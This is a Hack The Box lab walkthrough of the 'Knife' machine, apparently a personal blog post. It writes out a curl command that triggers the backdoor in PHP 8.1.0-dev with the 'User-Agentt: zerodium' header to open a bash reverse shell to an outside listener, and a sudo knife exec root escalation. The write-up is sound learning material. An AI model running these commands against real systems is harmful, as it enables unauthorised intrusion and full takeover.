---
title: "Hackthebox Knife Walkthrough"
description: "Hackthebox Knife Walkthrough"
date: 2026-11-01 09:14:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Knife,Walkthrough,Linux]
image :
    path : /assets/img/knife/banner.png
---

- Knife is a Linux Easy Level Machine . the whole box hinges on a backdoored version of PHP , `8.1.0-dev` , which ships with a hidden RCE triggered by a special header , and then a trivial `sudo` on the `knife` command for root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap to start .

```
$ nmap -sC -sV -p- 10.129.201.90 --min-rate=5000 -oN knife.nmap

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Emergent Medical Idea
```

- only ssh and http . the website itself is a plain brochure page with nothing to click , so the lead has to be in the tech stack . i run whatweb and that is where it gets interesting .

```
$ whatweb http://10.129.201.90/
... PHP[8.1.0-dev], X-Powered-By[PHP/8.1.0-dev]
```

![](/assets/img/knife/20260117200802.png)

- `PHP 8.1.0-dev` is not a normal version . that specific dev build was backdoored , someone slipped a malicious commit into the source that adds a hidden RCE . if you send a header called `User-Agentt` (two t's) starting with `zerodium` , whatever php code you put after it gets executed .

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- so i just curl the site with that header and drop a reverse shell into it .

```
$ curl -H 'User-Agentt: zerodiumsystem("bash -c '"'"'bash -i >& /dev/tcp/10.10.14.132/4444 0>&1'"'"'");' http://10.129.201.90/
```

- my listener catches a shell as `james` , and the user flag is right there .

```
james@knife:/$ whoami
james
james@knife:/$ cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- first thing , `sudo -l` .

```
james@knife:/$ sudo -l

User james may run the following commands on knife:
    (root) NOPASSWD: /usr/bin/knife
```

- james can run `knife` as root with no password . `knife` is the Chef management command , and it has a built-in `exec` that runs Ruby , so i just tell it to exec a shell . instant root .

```
james@knife:/$ sudo /usr/bin/knife exec -E 'exec "/bin/bash"'
root@knife:/# cat /root/root.txt
```

- and that's Knife owned . it's a very clean easy box , the only real trick is spotting that `8.1.0-dev` is the backdoored PHP build and knowing the `User-Agentt` / `zerodium` trigger , then `knife exec` hands you root on a plate . a good reminder to always check exact version strings , not just the service .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
